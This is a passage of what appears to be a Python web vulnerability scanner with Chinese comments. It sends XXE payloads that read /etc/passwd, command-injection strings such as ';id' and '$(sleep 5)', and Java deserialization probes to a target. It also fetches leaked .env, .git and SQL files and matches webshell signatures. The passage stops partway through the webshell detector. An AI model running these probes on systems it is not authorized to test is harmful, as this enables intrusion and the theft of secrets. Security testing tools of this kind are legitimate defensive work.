        self.results["c_vuln_scan"] = {"found": len(c_issues)}
        self._log(f"C/C++漏洞探测完成，发现 {len(c_issues)} 个问题")



    def xxe_scan(self):
        """XXE漏洞探测 - XML外部实体注入"""
        self._log("开始XXE漏洞探测...")
        if self.is_stopped():
            return

        http_info = self.results.get("http_info", {})
        if not http_info:
            return

        scheme = next(iter(http_info))
        base_url = f"{scheme}://{self.domain}"

        xxe_issues = []

        # 1. XML端点探测
        xml_endpoints = [
            ("/api/xml", "XML API端点"),
            ("/api/v1/xml", "XML API v1端点"),
            ("/xml", "XML端点"),
            ("/upload", "上传端点"),
            ("/api/upload", "API上传端点"),
            ("/file/upload", "文件上传端点"),
            ("/import", "导入端点"),
            ("/api/import", "API导入端点"),
            ("/soap", "SOAP服务端点"),
            ("/wsdl", "WSDL服务端点"),
            ("/api/soap", "SOAP API端点"),
            ("/xmlrpc.php", "XML-RPC端点"),
            ("/api/xmlrpc", "XML-RPC API端点"),
        ]

        # 2. XXE payload - 使用无害的外部实体(读取文件特征)
        xxe_payloads = [
            ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
             "Linux passwd文件读取"),
            ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>',
             "Windows win.ini文件读取"),
            ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1:5000/xxe_test">]><foo>&xxe;</foo>',
             "内网SSRF探测"),
            ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://127.0.0.1/evil.dtd">%xxe;]><foo/>',
             "外部DTD加载"),
            ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><foo>&xxe;</foo>',
             "主机名读取"),
        ]

        # 3. 探测Content-Type接受XML的端点
        def test_xxe_endpoint(path, desc):
            if self.is_stopped():
                return None
            # 先用正常XML探测是否解析XML
            try:
                normal_xml = '<?xml version="1.0"?><foo>test</foo>'
                r = self.session.post(
                    f"{base_url}{path}",
                    data=normal_xml,
                    headers={"Content-Type": "application/xml"},
                    timeout=5
                )
                # 如果接受XML(非415状态), 测试XXE
                if r.status_code != 415 and r.status_code != 404:
                    # 测试XXE payload
                    for payload, payload_desc in xxe_payloads:
                        if self.is_stopped():
                            return None
                        try:
                            rr = self.session.post(
                                f"{base_url}{path}",
                                data=payload,
                                headers={"Content-Type": "application/xml"},
                                timeout=5
                            )
                            text = rr.text.lower() if rr.text else ""
                            # 检测XXE成功标志
                            if "root:" in text or "[fonts]" in text:
                                return {
                                    "type": "XXE漏洞",
                                    "severity": "超高危",
                                    "cvss": 9.1,
                                    "detail": f"{payload_desc}: {path}",
                                    "url": f"{base_url}{path}",
                                    "method": "POST",
                                    "param": "XML Body",
                                    "proof": f"状态:{rr.status_code} - 响应中包含文件内容特征",
                                    "payload": payload[:100] + "...",
                                }
                            # 检测XML解析错误(可能存在XXE但payload未命中)
                            xml_errors = ["xml parsing", "xml error", "saxparse", "doctype", "entity"]
                            if any(err in text for err in xml_errors):
                                return {
                                    "type": "XXE可能存在",
                                    "severity": "中危",
                                    "cvss": 5.5,
                                    "detail": f"XML端点解析错误,可能存在XXE: {path}",
                                    "url": f"{base_url}{path}",
                                    "method": "POST",
                                    "param": "XML Body",
                                    "proof": f"状态:{rr.status_code} - XML解析错误响应",
                                    "payload": payload[:100] + "...",
                                }
                        except Exception:
                            continue
            except Exception:
                return None
            return None

        with ThreadPoolExecutor(max_workers=8) as executor:
            futures = [executor.submit(test_xxe_endpoint, p, d) for p, d in xml_endpoints]
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                result = future.result()
                if result:
                    xxe_issues.append(result)
                    self._log(f"发现XXE漏洞: {result['url']} - {result['detail']}", "WARN")

        for issue in xxe_issues:
            self._add_vulnerability(issue)

        self.results["xxe_scan"] = {"found": len(xxe_issues)}
        self._log(f"XXE漏洞探测完成，发现 {len(xxe_issues)} 个问题")



    def deserialize_scan(self):
        """反序列化漏洞探测 - Java/Python/PHP"""
        self._log("开始反序列化漏洞探测...")
        if self.is_stopped():
            return

        http_info = self.results.get("http_info", {})
        if not http_info:
            return

        scheme = next(iter(http_info))
        base_url = f"{scheme}://{self.domain}"

        deser_issues = []

        # 1. Java反序列化端点探测
        java_endpoints = [
            ("/invoker/JMXInvokerServlet", "JMX Invoker Servlet"),
            ("/invoker/EJBInvokerServlet", "EJB Invoker Servlet"),
            ("/jmx-console/", "JMX控制台"),
            ("/web-console/", "Web控制台"),
            ("/admin-console/", "管理员控制台"),
            ("/management/", "管理接口"),
            ("/api/rmi", "RMI接口"),
            ("/hessian", "Hessian服务"),
            ("/spring/invoker", "Spring Invoker"),
            ("/api/serialize", "序列化接口"),
        ]

        # 2. Python pickle反序列化端点
        python_endpoints = [
            ("/api/pickle", "Pickle接口"),
            ("/api/load", "加载接口"),
            ("/api/deserialize", "反序列化接口"),
            ("/api/unpickle", "Unpickle接口"),
        ]

        # 3. PHP反序列化端点
        php_endpoints = [
            ("/api/unserialize", "PHP反序列化接口"),
            ("/session_decode", "Session解码接口"),
        ]

        # 4. Java反序列化检测 - 发送魔术字节
        java_magic = bytes([
            0xac, 0xed, 0x00, 0x05, 0x73, 0x72, 0x00, 0x1a,
            0x6a, 0x61, 0x76, 0x61, 0x2e, 0x72, 0x6d, 0x69,
        ])

        def test_java_deser(path, desc):
            if self.is_stopped():
                return None
            try:
                r = self.session.post(
                    f"{base_url}{path}",
                    data=java_magic,
                    headers={"Content-Type": "application/octet-stream"},
                    timeout=5
                )
                # 异常响应可能是反序列化触发
                if r.status_code == 500 and r.text:
                    text = r.text.lower()
                    indicators = ["classnotfoundexception", "classnotfound", "deserializ",
                                  "objectinputstream", "invocationtarget"]
                    if any(ind in text for ind in indicators):
                        return {
                            "type": "Java反序列化漏洞",
                            "severity": "超高危",
                            "cvss": 9.8,
                            "detail": f"Java反序列化端点暴露: {desc}",
                            "url": f"{base_url}{path}",
                            "method": "POST",
                            "param": "Binary Body",
                            "proof": f"状态:{r.status_code} - 响应包含反序列化异常特征",
                            "payload": "Java序列化魔术字节",
                        }
                # 端点存在但需深入测试
                if r.status_code == 200 or r.status_code == 204:
                    return {
                        "type": "反序列化端点暴露",
                        "severity": "高危",
                        "cvss": 7.5,
                        "detail": f"反序列化端点可访问: {desc}",
                        "url": f"{base_url}{path}",
                        "method": "POST",
                        "param": "Binary Body",
                        "proof": f"状态:{r.status_code} - 端点接受二进制数据",
                        "payload": "Java序列化魔术字节",
                    }
            except Exception:
                return None
            return None

        # 测试Java端点
        with ThreadPoolExecutor(max_workers=8) as executor:
            futures = [executor.submit(test_java_deser, p, d) for p, d in java_endpoints]
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                result = future.result()
                if result:
                    deser_issues.append(result)
                    self._log(f"发现反序列化漏洞: {result['url']}", "WARN")

        # 测试Python/PHP端点(简单存在性检测)
        all_other = python_endpoints + php_endpoints
        for path, desc in all_other:
            if self.is_stopped():
                break
            try:
                r = self.session.get(f"{base_url}{path}", timeout=5)
                if r.status_code == 200 and r.text and len(r.text) > 10:
                    deser_issues.append({
                        "type": "反序列化端点暴露",
                        "severity": "中危",
                        "cvss": 5.5,
                        "detail": f"反序列化端点可访问: {desc}",
                        "url": f"{base_url}{path}",
                        "method": "GET",
                        "proof": f"状态:{r.status_code}",
                        "payload": "",
                    })
                    self._log(f"发现反序列化端点: {base_url}{path}", "WARN")
            except Exception:
                continue

        for issue in deser_issues:
            self._add_vulnerability(issue)

        self.results["deserialize_scan"] = {"found": len(deser_issues)}
        self._log(f"反序列化漏洞探测完成，发现 {len(deser_issues)} 个问题")



    def command_injection_scan(self):
        """命令注入漏洞探测 - OS Command Injection"""
        self._log("开始命令注入漏洞探测...")
        if self.is_stopped():
            return

        http_info = self.results.get("http_info", {})
        if not http_info:
            return

        scheme = next(iter(http_info))
        base_url = f"{scheme}://{self.domain}"

        cmd_issues = []

        # 1. 测试端点
        test_endpoints = [
            "/api/ping", "/api/dns", "/api/lookup", "/api/traceroute",
            "/api/exec", "/api/execute", "/api/run", "/api/cmd",
            "/ping", "/dns", "/traceroute", "/exec",
            "/api/v1/ping", "/api/v1/exec", "/api/v1/cmd",
            "/api/system", "/system", "/api/sys",
        ]

        # 2. 命令注入payload (使用无害的延迟检测)
        cmd_payloads = [
            (";sleep 5;", "Linux分号延迟注入"),
            ("|sleep 5", "Linux管道延迟注入"),
            ("&&sleep 5", "Linux AND延迟注入"),
            ("&timeout 5", "Windows延迟注入"),
            ("`sleep 5`", "Linux反引号注入"),
            ("$(sleep 5)", "Linux命令替换注入"),
            (";id", "Linux id命令"),
            ("|id", "Linux管道id命令"),
            ("&&whoami", "Windows whoami命令"),
            (";uname -a", "Linux uname命令"),
        ]

        # 3. 参数名
        params_to_test = ["host", "ip", "cmd", "command", "exec", "target", "addr", "domain", "q", "query"]

        def test_cmd_injection(endpoint):
            if self.is_stopped():
                return []
            results = []
            for param in params_to_test[:5]:  # 限制参数数量
                if self.is_stopped():
                    break
                # 基准请求
                try:
                    base_start = time.time()
                    r_base = self.session.get(
                        f"{base_url}{endpoint}",
                        params={param: "127.0.0.1"},
                        timeout=8
                    )
                    base_time = time.time() - base_start
                    if r_base.status_code == 404:
                        break  # 端点不存在
                except Exception:
                    break

                # 测试延迟payload
                for payload, desc in cmd_payloads[:4]:  # 限制payload数量
                    if self.is_stopped():
                        break
                    try:
                        start = time.time()
                        r = self.session.get(
                            f"{base_url}{endpoint}",
                            params={param: f"127.0.0.1{payload}"},
                            timeout=10
                        )
                        elapsed = time.time() - start
                        # 检测延迟(基准+5秒)
                        if elapsed > base_time + 4.5 and elapsed < 15:
                            results.append({
                                "type": "命令注入漏洞",
                                "severity": "超高危",
                                "cvss": 9.8,
                                "detail": f"{desc}: {endpoint}?{param}=",
                                "url": f"{base_url}{endpoint}",
                                "method": "GET",
                                "param": param,
                                "proof": f"延迟{elapsed:.1f}秒(基准{base_time:.1f}秒)",
                                "payload": payload,
                            })
                            self._log(f"发现命令注入(延迟): {endpoint}?{param}={payload}", "WARN")
                            break  # 找到一个即可

                        # 检测响应中的命令输出
                        if r.text:
                            text = r.text.lower()
                            cmd_indicators = ["uid=", "gid=", "groups=", "root", "www-data",
                                             "nt authority", "administrator"]
                            if any(ind in text for ind in cmd_indicators):
                                results.append({
                                    "type": "命令注入漏洞",
                                    "severity": "超高危",
                                    "cvss": 9.8,
                                    "detail": f"{desc}响应包含命令输出: {endpoint}?{param}=",
                                    "url": f"{base_url}{endpoint}",
                                    "method": "GET",
                                    "param": param,
                                    "proof": f"响应中检测到命令执行结果",
                                    "payload": payload,
                                })
                                self._log(f"发现命令注入(输出): {endpoint}?{param}={payload}", "WARN")
                                break
                    except Exception:
                        continue
            return results

        with ThreadPoolExecutor(max_workers=10) as executor:
            futures = [executor.submit(test_cmd_injection, ep) for ep in test_endpoints]
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                results = future.result()
                cmd_issues.extend(results)

        for issue in cmd_issues:
            self._add_vulnerability(issue)

        self.results["command_injection_scan"] = {"found": len(cmd_issues)}
        self._log(f"命令注入漏洞探测完成，发现 {len(cmd_issues)} 个问题")



    def cors_abuse_scan(self):
        """CORS滥用漏洞探测 - 跨域资源共享配置不当"""
        self._log("开始CORS滥用漏洞探测...")
        if self.is_stopped():
            return

        http_info = self.results.get("http_info", {})
        if not http_info:
            return

        scheme = next(iter(http_info))
        base_url = f"{scheme}://{self.domain}"

        cors_issues = []

        # 测试端点
        cors_endpoints = ["/", "/api", "/api/user", "/api/users", "/api/account",
                          "/login", "/admin", "/api/admin", "/api/v1/user"]

        evil_origins = [
            "https://evil.com",
            "https://attacker.example.com",
            "http://localhost.evil.com",
            "https://sub.evil.com",
            "null",
        ]

        def test_cors_endpoint(path):
            if self.is_stopped():
                return []
            results = []
            for origin in evil_origins:
                if self.is_stopped():
                    break
                try:
                    r = self.session.get(
                        f"{base_url}{path}",
                        headers={"Origin": origin},
                        timeout=5
                    )
                    acao = r.headers.get("Access-Control-Allow-Origin", "")
                    acac = r.headers.get("Access-Control-Allow-Credentials", "")

                    # 检测反射任意Origin + 允许凭证
                    if acao == origin and acac.lower() == "true":
                        results.append({
                            "type": "CORS配置不当",
                            "severity": "高危",
                            "cvss": 8.1,
                            "detail": f"反射任意Origin且允许凭证: {path}",
                            "url": f"{base_url}{path}",
                            "method": "GET",
                            "proof": f"Origin: {origin} | ACAO: {acao} | ACAC: {acac}",
                            "payload": f"Origin: {origin}",
                        })
                        self._log(f"发现CORS滥用: {path} (Origin反射+凭证)", "WARN")
                        break  # 找到一个即可

                    # 检测通配符 + 凭证(违反CORS规范)
                    if acao == "*" and acac.lower() == "true":
                        results.append({
                            "type": "CORS配置不当",
                            "severity": "中危",
                            "cvss": 6.5,
                            "detail": f"通配符Origin+允许凭证: {path}",
                            "url": f"{base_url}{path}",
                            "method": "GET",
                            "proof": f"ACAO: * | ACAC: true",
                            "payload": "",
                        })
                        self._log(f"发现CORS配置: {path} (* + 凭证)", "WARN")
                        break

                    # 检测null Origin反射
                    if origin == "null" and acao == "null":
                        results.append({
                            "type": "CORS配置不当",
                            "severity": "中危",
                            "cvss": 6.5,
                            "detail": f"反射null Origin: {path}",
                            "url": f"{base_url}{path}",
                            "method": "GET",
                            "proof": f"ACAO: null (Origin: null)",
                            "payload": "Origin: null",
                        })
                        self._log(f"发现CORS null反射: {path}", "WARN")
                        break
                except Exception:
                    continue
            return results

        with ThreadPoolExecutor(max_workers=8) as executor:
            futures = [executor.submit(test_cors_endpoint, p) for p in cors_endpoints]
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                results = future.result()
                cors_issues.extend(results)

        for issue in cors_issues:
            self._add_vulnerability(issue)

        self.results["cors_abuse_scan"] = {"found": len(cors_issues)}
        self._log(f"CORS滥用探测完成，发现 {len(cors_issues)} 个问题")



    def open_redirect_scan(self):
        """开放重定向漏洞探测 - URL重定向滥用"""
        self._log("开始开放重定向漏洞探测...")
        if self.is_stopped():
            return

        http_info = self.results.get("http_info", {})
        if not http_info:
            return

        scheme = next(iter(http_info))
        base_url = f"{scheme}://{self.domain}"

        redirect_issues = []

        # 测试端点(常见的重定向参数端点)
        redirect_endpoints = [
            "/redirect", "/redir", "/url", "/go", "/return",
            "/returnUrl", "/return_url", "/next", "/callback",
            "/continue", "/dest", "/destination", "/target",
            "/to", "/link", "/goto", "/jump",
            "/login", "/auth", "/oauth", "/sso",
            "/api/redirect", "/api/url", "/api/callback",
        ]

        # 重定向参数名
        redirect_params = ["url", "redirect", "redirect_url", "redirect_uri", "return",
                           "returnUrl", "return_url", "next", "callback", "continue",
                           "dest", "destination", "target", "to", "goto", "link", "jump",
                           "rurl", "redirect_to", "redirectUrl"]

        # 恶意重定向目标
        evil_url = "https://evil.example.com"

        def test_redirect_endpoint(endpoint, param):
            if self.is_stopped():
                return None
            try:
                r = self.session.get(
                    f"{base_url}{endpoint}",
                    params={param: evil_url},
                    allow_redirects=False,  # 不跟随重定向
                    timeout=5
                )
                # 检查Location头
                location = r.headers.get("Location", "")
                if evil_url in location:
                    return {
                        "type": "开放重定向漏洞",
                        "severity": "中危",
                        "cvss": 6.1,
                        "detail": f"未验证的重定向: {endpoint}?{param}=",
                        "url": f"{base_url}{endpoint}",
                        "method": "GET",
                        "param": param,
                        "proof": f"Location: {location}",
                        "payload": evil_url,
                    }
                # 检查JS重定向
                if r.text and evil_url in r.text:
                    if "window.location" in r.text or "location.href" in r.text or "location.replace" in r.text:
                        return {
                            "type": "开放重定向漏洞(JS)",
                            "severity": "低危",
                            "cvss": 4.3,
                            "detail": f"JS重定向未验证: {endpoint}?{param}=",
                            "url": f"{base_url}{endpoint}",
                            "method": "GET",
                            "param": param,
                            "proof": f"响应中包含JS重定向到外部URL",
                            "payload": evil_url,
                        }
            except Exception:
                return None
            return None

        # 测试每个端点+参数组合(限制数量避免过慢)
        test_combos = []
        for ep in redirect_endpoints[:12]:
            for p in redirect_params[:6]:
                test_combos.append((ep, p))

        with ThreadPoolExecutor(max_workers=15) as executor:
            futures = [executor.submit(test_redirect_endpoint, ep, p) for ep, p in test_combos]
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                result = future.result()
                if result:
                    redirect_issues.append(result)
                    self._log(f"发现开放重定向: {result['url']}?{result.get('param','')}=", "WARN")

        for issue in redirect_issues:
            self._add_vulnerability(issue)

        self.results["open_redirect_scan"] = {"found": len(redirect_issues)}
        self._log(f"开放重定向漏洞探测完成，发现 {len(redirect_issues)} 个问题")



    def code_audit_scan(self):
        """代码审计模块 - 收集并分析网站源码中的漏洞模式"""
        self._log("开始代码审计扫描...")
        if self.is_stopped():
            return

        http_info = self.results.get("http_info", {})
        if not http_info:
            return

        scheme = next(iter(http_info))
        base_url = f"{scheme}://{self.domain}"

        audit_issues = []
        collected_files = []  # (url, content, file_type)

        # ========== 第一阶段：源码收集 ==========
        self._log("代码审计: 收集源码文件...")

        # 1. 可直接访问的源码文件探测
        source_files = [
            # PHP源码泄露
            ("/index.php.bak", "PHP", "PHP备份文件泄露"),
            ("/index.php~", "PHP", "PHP编辑器备份泄露"),
            ("/index.php.swp", "PHP", "PHP Vim临时文件泄露"),
            ("/index.php.swo", "PHP", "PHP Vim交换文件泄露"),
            ("/config.php.bak", "PHP", "PHP配置备份泄露"),
            ("/config.php~", "PHP", "PHP配置备份泄露"),
            ("/config.php.swp", "PHP", "PHP配置Vim文件泄露"),
            ("/.git/config", "Git", "Git配置泄露"),
            ("/.git/HEAD", "Git", "Git HEAD泄露"),
            ("/.git/index", "Git", "Git索引泄露"),
            ("/.svn/entries", "SVN", "SVN信息泄露"),
            ("/.DS_Store", "Mac", "Mac目录结构泄露"),
            ("/.env", "Env", "环境变量泄露"),
            ("/.env.bak", "Env", "环境变量备份泄露"),
            ("/www.zip", "Archive", "网站源码压缩包"),
            ("/web.zip", "Archive", "网站源码压缩包"),
            ("/src.zip", "Archive", "源代码压缩包"),
            ("/source.zip", "Archive", "源代码压缩包"),
            ("/backup.zip", "Archive", "备份压缩包"),
            ("/bak.zip", "Archive", "备份压缩包"),
            ("/site.zip", "Archive", "站点压缩包"),
            ("/html.zip", "Archive", "HTML压缩包"),
            ("/app.zip", "Archive", "应用压缩包"),
            ("/test.php", "PHP", "PHP测试文件"),
            ("/info.php", "PHP", "phpinfo信息泄露"),
            ("/phpinfo.php", "PHP", "phpinfo信息泄露"),
            ("/server-status", "Apache", "Apache服务器状态"),
            ("/server-info", "Apache", "Apache服务器信息"),
            ("/web.config.bak", "ASP.NET", "IIS配置备份"),
            ("/web.config~", "ASP.NET", "IIS配置备份"),
            # JavaScript敏感文件
            ("/app.js", "JavaScript", "前端主应用JS"),
            ("/main.js", "JavaScript", "前端主JS"),
            ("/index.js", "JavaScript", "前端JS入口"),
            ("/static/js/app.js", "JavaScript", "静态JS文件"),
            ("/static/js/main.js", "JavaScript", "静态JS文件"),
            ("/assets/app.js", "JavaScript", "资源JS文件"),
            ("/assets/main.js", "JavaScript", "资源JS文件"),
            ("/bundle.js", "JavaScript", "打包JS文件"),
            ("/vendor.js", "JavaScript", "第三方库JS"),
            ("/chunk.js", "JavaScript", "代码分片"),
            ("/api.js", "JavaScript", "API调用JS"),
            ("/config.js", "JavaScript", "前端配置JS"),
            ("/settings.js", "JavaScript", "设置JS"),
            # Java源码泄露
            ("/WEB-INF/web.xml.bak", "Java", "Java Web配置备份"),
            ("/WEB-INF/classes/", "Java", "Java类文件目录"),
            ("/.classpath", "Java", "Java类路径泄露"),
            ("/.project", "Java", "Java项目文件"),
            # Python源码
            ("/app.py.bak", "Python", "Flask应用备份"),
            ("/main.py.bak", "Python", "主程序备份"),
            ("/config.py.bak", "Python", "配置文件备份"),
            ("/requirements.txt", "Python", "Python依赖文件"),
            ("/package.json", "Node.js", "Node.js项目配置"),
            ("/package-lock.json", "Node.js", "Node.js依赖锁"),
            ("/yarn.lock", "Node.js", "Yarn依赖锁"),
            ("/node_modules/", "Node.js", "Node.js模块目录"),
            # 备份文件
            ("/backup.sql", "SQL", "SQL备份文件"),
            ("/database.sql", "SQL", "数据库SQL文件"),
            ("/dump.sql", "SQL", "数据库导出"),
        ]

        def fetch_source_file(path, ftype, desc):
            if self.is_stopped():
                return None
            try:
                r = self.session.get(f"{base_url}{path}", timeout=5, allow_redirects=False)
                if r.status_code == 200 and r.text and len(r.text) > 50:
                    # 判断是否真的是源码(非HTML页面)
                    if ftype == "PHP" and not r.text.strip().startswith('<!DOCTYPE') and '<?php' in r.text:
                        return (f"{base_url}{path}", r.text, ftype, desc)
                    elif ftype in ["JavaScript", "Node.js"] and ('function' in r.text or 'var ' in r.text or 'const ' in r.text or 'export' in r.text):
                        return (f"{base_url}{path}", r.text, ftype, desc)
                    elif ftype in ["Git", "SVN", "Env", "SQL", "Archive", "Mac", "Apache", "ASP.NET", "Java", "Python"]:
                        # 敏感文件,只要存在就记录
                        return (f"{base_url}{path}", r.text[:5000], ftype, desc)
                return None
            except Exception:
                return None

        with ThreadPoolExecutor(max_workers=15) as executor:
            futures = [executor.submit(fetch_source_file, p, t, d) for p, t, d in source_files]
            for future in as_completed(futures):
                if self.is_stopped():
                    break
                result = future.result()
                if result:
                    collected_files.append(result)
                    self._log(f"发现源码文件: {result[0]} ({result[2]})", "WARN")

        self._log(f"代码审计: 收集到 {len(collected_files)} 个源码文件")

        # ========== 第二阶段：代码静态分析 ==========
        if collected_files:
            self._log("代码审计: 开始静态分析...")

        for file_url, content, ftype, desc in collected_files:
            if self.is_stopped():
                break

            if ftype == "PHP":
                issues = self._audit_php_code(content, file_url)
                audit_issues.extend(issues)
            elif ftype == "JavaScript":
                issues = self._audit_js_code(content, file_url)
                audit_issues.extend(issues)
            elif ftype in ["Git", "SVN", "Env", "SQL", "Archive", "Mac", "Apache", "ASP.NET"]:
                # 敏感文件直接作为信息泄露
                audit_issues.append({
                    "type": "敏感信息泄露",
                    "severity": "高危",
                    "cvss": 7.5,
                    "detail": f"{desc}: {file_url}",
                    "url": file_url,
                    "method": "GET",
                    "proof": f"文件大小: {len(content)} 字节",
                    "payload": "",
                })
            elif ftype == "Python":
                issues = self._audit_python_code(content, file_url)
                audit_issues.extend(issues)

        # ========== 第三阶段：JS文件API密钥/敏感信息扫描 ==========
        self._log("代码审计: 扫描JS文件中的敏感信息...")
        js_endpoints = [
            "/js/", "/static/js/", "/assets/js/", "/_nuxt/", "/_next/static/",
            "/build/", "/dist/", "/bundle/",
        ]

        # 收集页面中引用的JS文件
        try:
            r = self.session.get(base_url, timeout=5)
            if r.status_code == 200 and r.text:
                import re as _re
                js_srcs = _re.findall(r'<script[^>]+src=["\']([^"\']+\.js[^"\']*)["\']', r.text)
                for js_src in js_srcs[:10]:  # 限制数量
                    if self.is_stopped():
                        break
                    if js_src.startswith('http'):
                        continue
                    if not js_src.startswith('/'):
                        js_src = '/' + js_src
                    js_url = f"{base_url}{js_src}"
                    try:
                        jr = self.session.get(js_url, timeout=5)
                        if jr.status_code == 200 and jr.text and len(jr.text) > 100:
                            issues = self._audit_js_code(jr.text, js_url)
                            audit_issues.extend(issues)
                    except Exception:
                        pass
        except Exception:
            pass

        for issue in audit_issues:
            self._add_vulnerability(issue)

        self.results["code_audit"] = {
            "collected_files": len(collected_files),
            "found_issues": len(audit_issues),
            "files": [{"url": f[0], "type": f[2], "desc": f[3]} for f in collected_files[:20]],
        }
        self._log(f"代码审计完成，发现 {len(audit_issues)} 个问题（{len(collected_files)} 个源码文件）")



    def webshell_detect(self):
        """Webshell检测 - 冰蝎/菜刀/蚁剑/哥斯拉等常见后门木马探测"""
        self._log("开始Webshell检测...")
        if self.is_stopped():
            return

        http_info = self.results.get("http_info", {})
        if not http_info:
            return

        scheme = next(iter(http_info))
        base_url = f"{scheme}://{self.domain}"

        webshell_issues = []

        # ========== 常见Webshell路径字典 ==========
        webshell_paths = [
            # 中国菜刀 (China Chopper)
            ("/shell.php", "菜刀木马", "超高危"),
            ("/cmd.php", "菜刀木马", "超高危"),
            ("/c.php", "菜刀木马", "超高危"),
            ("/b.php", "菜刀木马", "超高危"),
            ("/a.php", "菜刀木马", "超高危"),
            ("/x.php", "菜刀木马", "超高危"),
            ("/xiao.php", "菜刀木马", "超高危"),
            ("/webshell.php", "菜刀木马", "超高危"),
            ("/backdoor.php", "后门木马", "超高危"),
            ("/bd.php", "后门木马", "超高危"),
            ("/muma.php", "木马文件", "超高危"),
            ("/mm.php", "木马文件", "超高危"),
            # 冰蝎 (Behinder) - 默认shell
            ("/shell.php", "冰蝎木马", "超高危"),
            ("/behinder.php", "冰蝎木马", "超高危"),
            ("/bx.php", "冰蝎木马", "超高危"),
            ("/behi.php", "冰蝎木马", "超高危"),
            ("/shell.aspx", "冰蝎Aspx木马", "超高危"),
            ("/shell.jsp", "冰蝎Jsp木马", "超高危"),
            ("/shell_custom.jsp", "冰蝎自定义Jsp", "超高危"),
            # 蚁剑 (AntSword)
            ("/ant.php", "蚁剑木马", "超高危"),
            ("/antsword.php", "蚁剑木马", "超高危"),
            ("/as.php", "蚁剑木马", "超高危"),
            ("/ant.jsp", "蚁剑Jsp木马", "超高危"),
            ("/ant.asp", "蚁剑Asp木马", "超高危"),
            # 哥斯拉 (Godzilla)
            ("/godzilla.php", "哥斯拉木马", "超高危"),
            ("/gz.php", "哥斯拉木马", "超高危"),
            ("/godz.php", "哥斯拉木马", "超高危"),
            ("/godzilla.jsp", "哥斯拉Jsp木马", "超高危"),
            ("/godzilla.aspx", "哥斯拉Aspx木马", "超高危"),
            ("/shell_mem.jsp", "哥斯拉内存马", "超高危"),
            # 其他常见Webshell
            ("/l.php", "一句话木马", "超高危"),
            ("/eval.php", "一句话木马", "超高危"),
            ("/system.php", "命令执行木马", "超高危"),
            ("/exec.php", "命令执行木马", "超高危"),
            ("/hacker.php", "黑客文件", "高危"),
            ("/hack.php", "黑客文件", "高危"),
            ("/root.php", "提权木马", "超高危"),
            ("/adminer.php", "数据库管理", "中危"),
            ("/admin.php.bak", "管理员备份", "高危"),
            # JSP Webshell
            ("/cmd.jsp", "JSP命令执行", "超高危"),
            ("/shell.jsp", "JSP木马", "超高危"),
            ("/webshell.jsp", "JSP Webshell", "超高危"),
            ("/jspspy.jsp", "JSP间谍", "高危"),
            ("/manage.jsp", "管理木马", "高危"),
            # ASPX Webshell
            ("/cmd.aspx", "Aspx命令执行", "超高危"),
            ("/webshell.aspx", "Aspx Webshell", "超高危"),
            ("/iisspy.aspx", "IIS间谍", "高危"),
            # 大马常见路径
            ("/db.php", "数据库管理木马", "高危"),
            ("/mysql.php", "MySQL管理", "高危"),
            ("/upfile.php", "上传木马", "高危"),
            ("/uploader.php", "上传脚本", "高危"),
            ("/phpspy.php", "PHP间谍", "高危"),
            ("/p0.php", "PHP大马", "高危"),
            ("/p.php", "PHP大马", "高危"),
            # 隐蔽后缀
            ("/shell.phtml", "Phtml木马", "超高危"),
            ("/shell.php5", "Php5木马", "超高危"),
            ("/shell.php4", "Php4木马", "超高危"),
            ("/shell.phar", "Phar木马", "超高危"),
            # 编辑器/管理器
            ("/fckeditor/", "FCK编辑器", "中危"),
            ("/ckeditor/", "CK编辑器", "中危"),
            ("/kindeditor/", "Kind编辑器", "中危"),
            ("/ueditor/", "UEditor", "中危"),
            ("/ewebeditor/", "eWebEditor", "中危"),
            # 常见上传目录
            ("/upload/shell.php", "上传目录木马", "超高危"),
            ("/uploads/shell.php", "上传目录木马", "超高危"),
            ("/upimg/shell.php", "图片目录木马", "超高危"),
            ("/images/shell.php", "图片目录木马", "超高危"),
            ("/files/shell.php", "文件目录木马", "超高危"),
            ("/data/shell.php", "数据目录木马", "超高危"),
            ("/cache/shell.php", "缓存目录木马", "超高危"),
            ("/temp/shell.php", "临时目录木马", "超高危"),
            ("/tmp/shell.php", "临时目录木马", "超高危"),
            # ASP后门
            ("/cmd.asp", "ASP命令执行", "超高危"),
            ("/shell.asp", "ASP木马", "超高危"),
            ("/webshell.asp", "ASP Webshell", "超高危"),
            ("/dama.asp", "ASP大马", "高危"),
        ]

        # ========== 检测逻辑 ==========
        def detect_webshell(path, name, severity):
            if self.is_stopped():
                return None
            try:
                # 先探测是否存在(HEAD请求)
                r = self.session.get(f"{base_url}{path}", timeout=5, allow_redirects=False)

                if r.status_code == 200 and r.text and len(r.text) > 10:
                    text = r.text

                    # 冰蝎特征检测
                    beholder_patterns = [
                        "assert(", "eval(", "base64_decode", "file_put_contents",
                        "passthru", "shell_exec", "system(",
                        "class_exists", "get_result", "create_function",
                        "@assert", "@eval", "str_rot13",
                    ]
                    is_behinder = 0
                    for pat in beholder_patterns:
                        if pat in text:
                            is_behinder += 1

                    # 冰蝎默认响应特征
                    if "md5" in text.lower() and ("assert" in text or "eval" in text) and is_behinder >= 2:
                        return {
                            "type": "冰蝎Webshell后门",
                            "severity": "超高危",
                            "cvss": 10.0,
                            "detail": f"检测到冰蝎类型Webshell: {name}",
                            "url": f"{base_url}{path}",
                            "method": "GET/POST",
                            "param": "pass (冰蝎连接密码)",
                            "proof": f"包含冰蝎特征码: {is_behinder}/{len(beholder_patterns)} 个匹配",
                            "payload": "冰蝎3.x/4.x 客户端连接",
                        }

                    # 中国菜刀特征检测
                    chopper_patterns = [
                        "eval($_POST", "assert($_POST", "assert($_GET",
                        "eval($_REQUEST", "assert($_REQUEST",
                        "system($_POST", "exec($_POST", "shell_exec($_POST",
                        "@eval(", "@assert(",
                    ]
                    is_chopper = 0
                    for pat in chopper_patterns:
                        if pat in text.replace(" ", ""):
                            is_chopper += 1

